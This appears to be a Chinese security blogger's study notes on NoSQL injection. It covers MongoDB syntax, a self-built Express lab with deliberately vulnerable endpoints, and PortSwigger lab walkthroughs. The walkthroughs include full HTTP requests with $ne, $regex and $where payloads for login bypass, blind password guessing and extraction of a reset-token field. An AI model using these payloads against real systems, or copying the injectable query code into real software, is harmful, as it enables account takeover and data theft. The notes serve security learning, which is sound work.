---
title: "NoSQL 注入学习"
description: "NoSQL 注入学习笔记：MongoDB 基础语法、认证绕过、盲注与 PortSwigger 靶场练习。"
pubDatetime: 2026-04-15T00:00:00+08:00
tags:
  - NoSQL
  - 注入
  - Web安全
draft: false
hideEditPost: true
---

## nosql



[Nosql 注入从零到一-先知社区](https://xz.aliyun.com/news/9363)



```
如下实例，我们在 users 数据库中创建一个 all_users 集合：

> use users
switched to db users
> db.createCollection("all_users")
{ "ok" : 1 }
>
```

```
{ "ok" : 1 } 固定返回特征
```



```
db.createCollection("all_users")

db.COLLECTION_NAME.insert(document)

db.all_users.insert({name: 'whoami', 
    description: 'the admin user',
    age: 19,
    status: 'A',
    groups: ['admins', 'users']
})

> db.lover.update({'age':19}, {$set:{'age':20}})
WriteResult({ "nMatched" : 0, "nUpserted" : 0, "nModified" : 0 })
>
> db.all_users.find().pretty()
{
    "_id" : ObjectId("60fa854cf8aaaf4f21049148"),
    "name" : "whoami",
    "description" : "the admin user",
    "age" : 20,
    "status" : "A",
    "groups" : [
        "admins",
        "users"
    ]
}
>


db.all_users.save({
    "_id" : ObjectId("60fa854cf8aaaf4f21049148"),
    "name" : "whoami",
    "description" : "the admin user",
    "age" : 21,
    "status" : "A",
    "groups" : [
        "admins",
        "users"
    ]
})

如果你需要以易读的方式来读取数据，可以使用 pretty() 方法以格式化的方式来显示所有文档：

> db.all_users.find({"age":20}).pretty()
{
    "_id" : ObjectId("60fa854cf8aaaf4f21049148"),
    "name" : "whoami",
    "description" : "the admin user",
    "age" : 20,
    "status" : "A",
    "groups" : [
        "admins",
        "users"
    ]
}
>


操作	格式	范例	RDBMS 中的类似语句
等于	{<key>:<value>}	db.love.find({"name":"whoami"}).pretty()	where name = 'whoami'
小于	{<key>:{$lt:<value>}}	db.love.find({"age":{$lt:19}}).pretty()	where age < 19
小于或等于	{<key>:{$lte:<value>}}	db.love.find({"age":{$lte:19}}).pretty()	where likes <= 19
大于	{<key>:{$gt:<value>}}	db.love.find({"age":{$gt:19}}).pretty()	where likes > 19
大于或等于	{<key>:{$gte:<value>}}	db.love.find({"age":{$gte:19}}).pretty()	where likes >= 19
不等于	{<key>:{$ne:<value>}}	db.love.find({"age":{$ne:19}}).pretty()	where likes != 19



```

大概有了些了解，打个靶场。

```go
> use users  不存在则创建
switched to db users
> db.createCollection("all_users")  创建文档集合
{ "ok" : 1 }
>

插入集合

db.all_users.insert({name: 'whoami', 
    description: 'the admin user',
    age: 19,
    status: 'A',
    groups: ['admins', 'users']
})

插入多一个单引号的报错

[Error] SyntaxError: missing } after property list
at line 4, column 14



查询集合列表

db.all_users.find()

更新


db.collection.update(
   <query>,
   <update>,
   {
     upsert: <boolean>,
     multi: <boolean>,
     writeConcern: <document>
   }
)

db.all_users.update({'age':10}, {$set:{'age':21111}})


保存

db.all_users.save({
    "_id" : ObjectId("60fa854cf8aaaf4f21049148"),
    "name" : "whoami",
    "description" : "the admin user",
    "age" : 21,
    "status" : "A",
    "groups" : [
        "admins",
        "users"
    ]
})

_id存在则更新，不存在则插人

查询

db.collection.find(query, projection)

db.all_users.find({"age":"20"})


双引号可以加也可以不加，也可以单引号


```

![image-20251111144831898](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111144831898.png?imageMogr2/format/webp)



| 操作       | 格式                     | 范例                                       | RDBMS 中的类似语句      |
| ---------- | ------------------------ | ------------------------------------------ | ----------------------- |
| 等于       | `{<key>:<value>}`        | `db.love.find({"name":"whoami"}).pretty()` | `where name = 'whoami'` |
| 小于       | `{<key>:{$lt:<value>}}`  | `db.love.find({"age":{$lt:19}}).pretty()`  | `where age < 19`        |
| 小于或等于 | `{<key>:{$lte:<value>}}` | `db.love.find({"age":{$lte:19}}).pretty()` | `where likes <= 19`     |
| 大于       | `{<key>:{$gt:<value>}}`  | `db.love.find({"age":{$gt:19}}).pretty()`  | `where likes > 19`      |
| 大于或等于 | `{<key>:{$gte:<value>}}` | `db.love.find({"age":{$gte:19}}).pretty()` | `where likes >= 19`     |
| 不等于     | `{<key>:{$ne:<value>}}`  | `db.love.find({"age":{$ne:19}}).pretty()`  | `where likes != 19`     |

21111



db.all_users.find({$or:[{age:19},{age:21111}]})



![image-20251111150341494](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111150341494.png?imageMogr2/format/webp)

![image-20251111150348249](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111150348249.png?imageMogr2/format/webp)

{组合的是一个and条件}



```go
php下利用

username[$ne]=1&password[$ne]=1


array(
    'username' => array('$ne' => 1),
    'password' => array('$ne' => 1)
)


 db.users.find({'username':{$ne:1}, 'password':{$ne:1}})
{ "_id" : ObjectId("60fa9c7b257f18542b68c4b8"), "username" : "admin", "password" : "123456" }
{ "_id" : ObjectId("60fa9c80257f18542b68c4b9"), "username" : "whoami", "password" : "657260" }
{ "_id" : ObjectId("60fa9c85257f18542b68c4ba"), "username" : "bunny", "password" : "964795" }
{ "_id" : ObjectId("60fa9c88257f18542b68c4bb"), "username" : "bob", "password" : "965379" }

string拼接利用

username=admin', $or: [ {}, {'a': 'a&password=' }], $comment: '123456
                                    |
{ username: 'admin', $or: [ {}, {'a':'a', password: '' }], $comment: '123456'}



javascript

db.all_users.find({ $where: "function(){return(this.name == 'whoamsi'||'1')}" })

```

![image-20251111153102010](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111153102010.png?imageMogr2/format/webp)



```go
'||'1  

||非空字符串会被隐式转换会true

```



```
db.all_users.find({name:{$regex:'.{6}'}})


.{6}匹配任意字符6次



```

![image-20251111162659345](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111162659345.png?imageMogr2/format/webp)



```go
即可按位猜解
```





### 自己的靶场

```go
const express = require('express');
const mongoose = require('mongoose');
const bodyParser = require('body-parser');

const app = express();
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

// 连接远程 MongoDB（替换为你的远程服务器信息）
const mongoUri = 'mongodb://user:********@x.x.x.x:27017/nosql-lab?authSource=admin';
mongoose.connect(mongoUri, {
  useNewUrlParser: true,
  useUnifiedTopology: true
})
.then(() => console.log('已连接远程 MongoDB'))
.catch(err => console.error('连接失败：', err));

// 定义数据模型（用户、商品、订单，覆盖多场景）
const User = mongoose.model('User', {
  username: String,
  password: String,
  email: String,
  role: String, // admin/user/guest
  age: Number
});

const Product = mongoose.model('Product', {
  name: String,
  price: Number,
  category: String,
  stock: Number
});

const Order = mongoose.model('Order', {
  userId: mongoose.Types.ObjectId, // 关联用户ID
  productId: mongoose.Types.ObjectId, // 关联商品ID
  quantity: Number,
  status: String // pending/paid/shipped
});

// 初始化测试数据（首次运行时执行）
async function initTestData() {
  // 清空现有数据（测试用）
  await User.deleteMany({});
  await Product.deleteMany({});
  await Order.deleteMany({});

  // 创建用户
  await User.create([
    { username: 'admin', password: 'SecurePass123!', email: 'admin@test.com', role: 'admin', age: 30 },
    { username: 'alice', password: 'AlicePass456', email: 'alice@test.com', role: 'user', age: 25 },
    { username: 'bob', password: 'BobPass789', email: 'bob@test.com', role: 'user', age: 28 }
  ]);

  // 创建商品
  const products = await Product.create([
    { name: 'Laptop', price: 999, category: 'electronics', stock: 50 },
    { name: 'Mouse', price: 25, category: 'electronics', stock: 200 },
    { name: 'Shirt', price: 30, category: 'clothing', stock: 100 }
  ]);

  // 创建订单（关联用户和商品）
  const users = await User.find();
  await Order.create([
    { userId: users[1]._id, productId: products[0]._id, quantity: 1, status: 'paid' },
    { userId: users[2]._id, productId: products[1]._id, quantity: 2, status: 'pending' }
  ]);

  console.log('测试数据初始化完成');
}
initTestData();

// ==============================================
// 场景1：登录认证绕过（基础 $ne 注入）
// ==============================================
app.post('/login', async (req, res) => {
  const { username, password } = req.body;
  // 漏洞：直接将用户输入作为查询条件
  const user = await User.findOne({ username, password });
  if (user) {
    res.json({ success: true, message: `登录成功，角色：${user.role}`, user: { username: user.username, role: user.role } });
  } else {
    res.json({ success: false, message: '用户名或密码错误' });
  }
});

// ==============================================
// 场景2：$regex 盲注（猜解用户名/密码）
// ==============================================
app.get('/user-search', async (req, res) => {
  const prefix = req.query.prefix;
  // 漏洞：使用用户输入直接作为正则表达式前缀
  const users = await User.find({ username: { $regex: `^${prefix}` } });
  if (users.length > 0) {
    res.json({ success: true, count: users.length });
  } else {
    res.json({ success: false, message: '无匹配用户' });
  }
});

// ==============================================
// 场景3：$where 注入（JavaScript 代码执行）
// ==============================================
app.get('/product-filter', async (req, res) => {
  const minPrice = req.query.minPrice;
  // 漏洞：使用 $where 拼接用户输入（允许执行任意 JS）
  const products = await Product.find({
    $where: `this.price >= ${minPrice}` // 危险！用户可注入 JS 代码
  });
  res.json({ products: products.map(p => ({ name: p.name, price: p.price })) });
});

// ==============================================
// 场景4：批量操作注入（$in 滥用）
// ==============================================
app.post('/batch-delete', async (req, res) => {
  const { productIds } = req.body;
  // 漏洞：直接将用户输入作为 $in 的参数（可注入查询条件）
  const result = await Product.deleteMany({ _id: { $in: productIds } });
  res.json({ success: true, deletedCount: result.deletedCount });
});

// ==============================================
// 场景5：IDOR 结合 NoSQL 注入（越权访问订单）
// ==============================================
app.get('/order', async (req, res) => {
  const userId = req.query.userId;
  // 漏洞：直接用用户输入的 userId 查询订单（未验证权限）
  const orders = await Order.find({ userId })
    .populate('userId', 'username')
    .populate('productId', 'name');
  res.json({ orders });
});

// ==============================================
// 场景6：数组注入（$all/$size 滥用）
// ==============================================
app.get('/filter-by-categories', async (req, res) => {
  const categories = req.query.categories ? req.query.categories.split(',') : [];
  // 漏洞：直接将用户输入的数组作为 $all 条件（可注入操作符）
  const products = await Product.find({ category: { $all: categories } });
  res.json({ products: products.map(p => ({ name: p.name, category: p.category })) });
});

// 启动服务
const port = 3000;
app.listen(port, () => {
  console.log(`本地靶场运行在 http://localhost:${port}`);
  console.log('注入场景列表：');
  console.log('1. POST /login - 认证绕过（$ne）');
  console.log('2. GET /user-search?prefix=xxx - $regex 盲注');
  console.log('3. GET /product-filter?minPrice=xxx - $where 代码注入');
  console.log('4. POST /batch-delete - $in 批量操作注入');
  console.log('5. GET /order?userId=xxx - IDOR 结合注入');
  console.log('6. GET /filter-by-categories?categories=xxx - 数组注入');
});

```

![image-20251111163310349](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111163310349.png?imageMogr2/format/webp)



```go
{"username":{},"password":"1"}
```

```go
app.post('/login', async (req, res) => {
  const { username, password } = req.body;
  // 漏洞：直接将用户输入作为查询条件
  const user = await User.findOne({ username, password });
  if (user) {
    res.json({ success: true, message: `登录成功，角色：${user.role}`, user: { username: user.username, role: user.role } });
  } else {
    res.json({ success: false, message: '用户名或密码错误' });
  }
});


```

![image-20251111163715509](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111163715509.png?imageMogr2/format/webp)

这种nosql注入还是挺难察觉的个人感觉，后期考虑加到插件里面去检测



```go
// ==============================================
// 场景2：$regex 盲注（猜解用户名/密码）
// ==============================================
app.get('/user-search', async (req, res) => {
  const prefix = req.query.prefix;
  // 漏洞：使用用户输入直接作为正则表达式前缀
  const users = await User.find({ username: { $regex: `^${prefix}` } });
  if (users.length > 0) {
    res.json({ success: true, count: users.length });
  } else {
    res.json({ success: false, message: '无匹配用户' });
  }
});
```

```go
GET /user-search?prefix=^^^^^^ HTTP/1.1
Host: vul.ink:3000
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive


```





```go
app.get('/product-filter', async (req, res) => {
  const minPrice = req.query.minPrice;
  // 漏洞：使用 $where 拼接用户输入（允许执行任意 JS）
  const products = await Product.find({
    $where: `this.price >= ${minPrice}` // 危险！用户可注入 JS 代码
  });
  res.json({ products: products.map(p => ({ name: p.name, price: p.price })) });
});
```

![image-20251111164305435](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111164305435.png?imageMogr2/format/webp)



```go
GET /product-filter?minPrice=(sleep(200)) HTTP/1.1
Host: vul.ink:3000
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive



or
payload:

1'||'1
```

大概查不多了，去看眼burpsuite靶场





```go
# 拉取 MongoDB 镜像
sudo docker pull mongo:latest

# 创建数据卷（持久化数据）
sudo docker volume create mongo-data

# 启动容器（设置用户名、密码，开放 27017 端口）
# 注意：替换 YOUR_USERNAME 和 YOUR_PASSWORD 为实际账号密码
sudo docker run -d \
  --name mongo-auth \
  -p 27017:27017 \
  -v mongo-data:/data/db \
  -e MONGO_INITDB_ROOT_USERNAME=YOUR_USERNAME \
  -e MONGO_INITDB_ROOT_PASSWORD=YOUR_PASSWORD \
  mongo:latest



```





### [All labs | Web Security Academy](https://portswigger.net/web-security/all-labs#nosql-injection)



```
https://0af1009203dd81c580dea368002e0065.web-security-academy.net/filter?category=1%27||1||%271

'||1||'1

%00可以阶段mongodb字符串

```

[实验室：利用 NoSQL 运算符注入绕过身份验证 |网络安全学院](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-bypass-authentication)



```go
POST /login HTTP/2
Host: 0ab200600367ee01805f3aed00e2007f.web-security-academy.net
Cookie: session=j6UJD1UORrxB8NVF4u7hSjMBJ9WYOMck
Content-Length: 56
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Origin: https://0ab200600367ee01805f3aed00e2007f.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0ab200600367ee01805f3aed00e2007f.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i

{"username":{"$regex":"admin.*"},"password":{"$ne":"1"}}
```

xxx.* 匹配xxx开头的字符串



```go
GET /user/lookup?user=xxxx'||1==1||' HTTP/2
Host: 0a72007d037468f780b444c600c3008e.web-security-academy.net
Cookie: session=x5IRh5TpJQHlu4D3WAL1rEIAD5nowzJP
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0a72007d037468f780b444c600c3008e.web-security-academy.net/my-account?id=wiener
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i


```



![image-20251111195124739](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111195124739.png?imageMogr2/format/webp)



```go
GET /user/lookup?user=administrator'%26%261==1||' HTTP/2
Host: 0a72007d037468f780b444c600c3008e.web-security-academy.net
Cookie: session=x5IRh5TpJQHlu4D3WAL1rEIAD5nowzJP
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0a72007d037468f780b444c600c3008e.web-security-academy.net/my-account?id=wiener
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i


HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 96

{
  "username": "administrator",
  "email": "admin@normal-user.net",
  "role": "administrator"
}


GET /user/lookup?user=administrator'%26%261==2||' HTTP/2
Host: 0a72007d037468f780b444c600c3008e.web-security-academy.net
Cookie: session=x5IRh5TpJQHlu4D3WAL1rEIAD5nowzJP
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0a72007d037468f780b444c600c3008e.web-security-academy.net/my-account?id=wiener
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i




HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 38

{
  "message": "Could not find user"
}

猜密码



```



![image-20251111195412372](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111195412372.png?imageMogr2/format/webp)





爆破



![image-20251111195702424](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111195702424.png?imageMogr2/format/webp)



ekkvgxup

[实验室：利用 NoSQL 运算符注入提取未知字段 |Web 安全学院](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields)



```go
POST /login HTTP/2
Host: 0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Cookie: session=TsBhBvXNTN1BY2ClPRXUCUHQ6lSoaZpK
Content-Length: 55
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Origin: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i

{"username":{"$regex":"c§a§.{4}"},"password":{"$ne":null}}

得到锁定账户


carlos


```

![image-20251111201235027](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111201235027.png?imageMogr2/format/webp)

重置密码无效



返回登录口位置

```go
POST /login HTTP/2
Host: 0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Cookie: session=TsBhBvXNTN1BY2ClPRXUCUHQ6lSoaZpK
Content-Length: 59
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Origin: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i

{"username":"carlos","password":{"$ne":null},"$where":"0" }
```

增加$where字段，and条件提示失败，说明$where作为了and条件带入了查询之中

理论来讲，有$where我们就可以看到返回匹配的user的各种字段信息，包括key和vaule，然后根据bool判断返回结果来判断值



![image-20251111202016605](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111202016605.png?imageMogr2/format/webp)



一共5个key

```go
0 _id
1 username
2 password
3 email
4


```







![image-20251111202614058](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111202614058.png?imageMogr2/format/webp)



记得==两个等于号



![image-20251111202627845](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111202627845.png?imageMogr2/format/webp)



爆破得email





![image-20251111202803554](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111202803554.png?imageMogr2/format/webp)



爆破



![image-20251111203000535](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111203000535.png?imageMogr2/format/webp)



passwordReset



整体得字段值如下



```go
0 _id
1 username
2 password
3 email
4 passwordReset



```

猜解passwordReset值



![image-20251111203455565](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111203455565.png?imageMogr2/format/webp)

![image-20251111203848644](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111203848644.png?imageMogr2/format/webp)



```go
e70e8ed06059eb67
```

参数如何使用？



![image-20251111203918444](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111203918444.png?imageMogr2/format/webp)



猜测key复用找回密码接口





![image-20251111203936118](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111203936118.png?imageMogr2/format/webp)

fucknosql



![image-20251111204010103](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111204010103.png?imageMogr2/format/webp)

success!

![image-20251111204023963](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20251111204023963.png?imageMogr2/format/webp)

```go
POST /login HTTP/2
Host: 0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Cookie: session=TsBhBvXNTN1BY2ClPRXUCUHQ6lSoaZpK
Content-Length: 87
Sec-Ch-Ua-Platform: "Windows"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Origin: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0af1001b0339d97580fb17f100a7003e.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Priority: u=1, i

{"username":"carlos","password":{"$ne":null},"$where":"this.passwordReset[§0§]=='§a§'" }

Object.keys(this).length>111


Object.keys(this)[4].length==5

...


```



nosql注入唯一的问题感觉就是检测比较难

如果返回的json字段值看到

_id,还有就是那种列名不固定的非结构化数据，可以多试试。
